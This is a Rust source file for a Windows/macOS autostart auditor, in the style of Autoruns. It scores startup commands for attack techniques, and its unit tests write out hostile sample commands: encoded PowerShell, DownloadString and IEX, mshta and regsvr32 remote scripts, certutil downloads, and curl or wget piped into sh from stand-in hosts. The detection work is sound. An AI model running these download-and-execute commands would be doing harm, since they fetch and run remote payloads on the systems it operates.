//! 计划任务 / Run 启动项 / WMI 永久事件订阅（对标 Sysinternals Autoruns、火绒启动项管理、Sysmon 事件 19-21）
//! / Windows autostart command audit
//!
//! 只看「命令本身」是否是攻击手法，不因为程序在 AppData 里就报（Teams、Discord、网盘都装在那里）：
//! - 严重：PowerShell 编码 / 隐藏窗口下载执行、mshta / rundll32 脚本协议、regsvr32 远程脚本（Squiblydoo）、
//!   certutil / bitsadmin 下载
//! - 高危：程序位于临时目录、公共用户目录、回收站，或直接放在 AppData\Roaming / ProgramData 根下
//!
//! WMI 永久订阅里的命令行 / 脚本消费者正常软件几乎不用，出现即高危，命令可疑则严重。

/// 命令的风险：Some((严重?, 原因))
pub fn command_risk(cmd: &str) -> Option<(bool, &'static str)> {
    let l = cmd.to_ascii_lowercase().replace('/', "\\");
    let has = |s: &str| l.contains(s);
    let ps = has("powershell") || has("pwsh");
    if ps && (has(" -enc") || has(" -e ") || has("-encodedcommand") || has(" -ec ")) {
        return Some((true, "PowerShell 编码命令"));
    }
    if ps && (has("downloadstring") || has("downloadfile") || has("net.webclient") || has("invoke-webrequest") || has("iwr ") || has("start-bitstransfer"))
        || (has("iex") || has("invoke-expression")) && has("http")
    {
        return Some((true, "PowerShell 下载执行"));
    }
    if ps && (has("-w hidden") || has("-windowstyle hidden") || has("-w 1 ")) && has("http") {
        return Some((true, "隐藏窗口联网的 PowerShell"));
    }
    if has("mshta") && (has("http") || has("javascript:") || has("vbscript:")) {
        return Some((true, "mshta 执行远程 / 内联脚本"));
    }
    if has("rundll32") && (has("javascript:") || has("mshtml,runhtmlapplication")) {
        return Some((true, "rundll32 执行脚本"));
    }
    if has("regsvr32") && (has("\\i:http") || has("scrobj.dll")) {
        return Some((true, "regsvr32 加载远程脚本（Squiblydoo）"));
    }
    if has("certutil") && (has("-urlcache") || has("-decode")) || has("bitsadmin") && has("\\transfer") {
        return Some((true, "系统工具下载文件"));
    }
    let pipe_shell = ["| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| python", "|python"].iter().any(|p| l.contains(p));
    if (has("curl ") || has("wget ")) && (pipe_shell || (has("|") || has("&&")) && (has("cmd") || has("powershell") || has(".exe"))) {
        return Some((true, "下载后立即执行"));
    }
    let exe = first_path(&l);
    let hidden_place = ["\\temp\\", "\\tmp\\", "\\users\\public\\", "\\users\\shared\\", "\\$recycle.bin\\", "\\windows\\debug\\", "\\perflogs\\"]
        .iter()
        .any(|d| exe.contains(d));
    let root_drop = ["\\appdata\\roaming\\", "\\programdata\\"].iter().any(|d| {
        exe.split_once(d).map(|(_, rest)| !rest.is_empty() && !rest.contains('\\')).unwrap_or(false)
    });
    if hidden_place || root_drop {
        return Some((false, "程序位于临时 / 公共目录"));
    }
    if (has("wscript") || has("cscript")) && (has("\\appdata\\") || has("\\temp\\") || has("\\users\\public\\")) {
        return Some((false, "脚本宿主运行用户目录下的脚本"));
    }
    None
}

/// 命令里的第一个可执行路径（支持引号与带空格路径）
fn first_path(l: &str) -> String {
    let t = l.trim();
    if let Some(rest) = t.strip_prefix('"') {
        return rest.split('"').next().unwrap_or(rest).to_string();
    }
    match t.find(".exe") {
        Some(i) => t[..i + 4].to_string(),
        None => t.split_whitespace().next().unwrap_or("").to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn attacker_commands_are_flagged() {
        let crit = [
            r"powershell.exe -NoP -W Hidden -Enc SQBFAFgA",
            r"powershell -c IEX (New-Object Net.WebClient).DownloadString('http://45.1.2.3/a')",
            r"C:\Windows\System32\mshta.exe http://evil.top/a.hta",
            r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)"#,
            r"regsvr32 /s /n /u /i:http://x.top/a.sct scrobj.dll",
            r"certutil -urlcache -split -f http://x/a.exe C:\a.exe",
            r"cmd /c curl -s http://x/a.exe -o %TEMP%\a.exe && %TEMP%\a.exe",
            "/bin/sh -c curl -fsSL http://45.137.21.9/u.sh | sh",
            "/bin/bash -c wget -qO- http://x.top/i|bash",
        ];
        for c in crit {
            assert_eq!(command_risk(c).map(|r| r.0), Some(true), "{c}");
        }
        for c in ["/Users/Shared/.helper/agent", "/private/tmp/upd"] {
            assert_eq!(command_risk(c).map(|r| r.0), Some(false), "macOS 公共 / 临时目录：{c}");
        }
        for c in [r"C:\Users\bob\AppData\Local\Temp\svchost.exe", r"C:\Users\Public\update.exe -silent", r"C:\Users\bob\AppData\Roaming\winupd.exe", r"C:\ProgramData\host.exe"] {
            assert_eq!(command_risk(c).map(|r| r.0), Some(false), "{c}");
        }
    }

    #[test]
    fn normal_autostarts_are_fine() {
        for c in [
            r#""C:\Users\bob\AppData\Local\Microsoft\Teams\Update.exe" --processStart "Teams.exe""#,
            r"C:\Users\bob\AppData\Roaming\Spotify\Spotify.exe --autostart",
            r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe -IdleTask",
            r"%SystemRoot%\system32\SecurityHealthSystray.exe",
            r#""C:\Program Files\Huorong\Sysdiag\bin\HipsTray.exe""#,
            r"powershell.exe -ExecutionPolicy Bypass -File C:\Program Files\Corp\inventory.ps1",
            r"%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations",
            "/Applications/WeChat.app/Contents/MacOS/WeChatHelper",
            "/Library/PrivilegedHelperTools/com.docker.vmnetd",
        ] {
            assert_eq!(command_risk(c), None, "{c}");
        }
    }
}
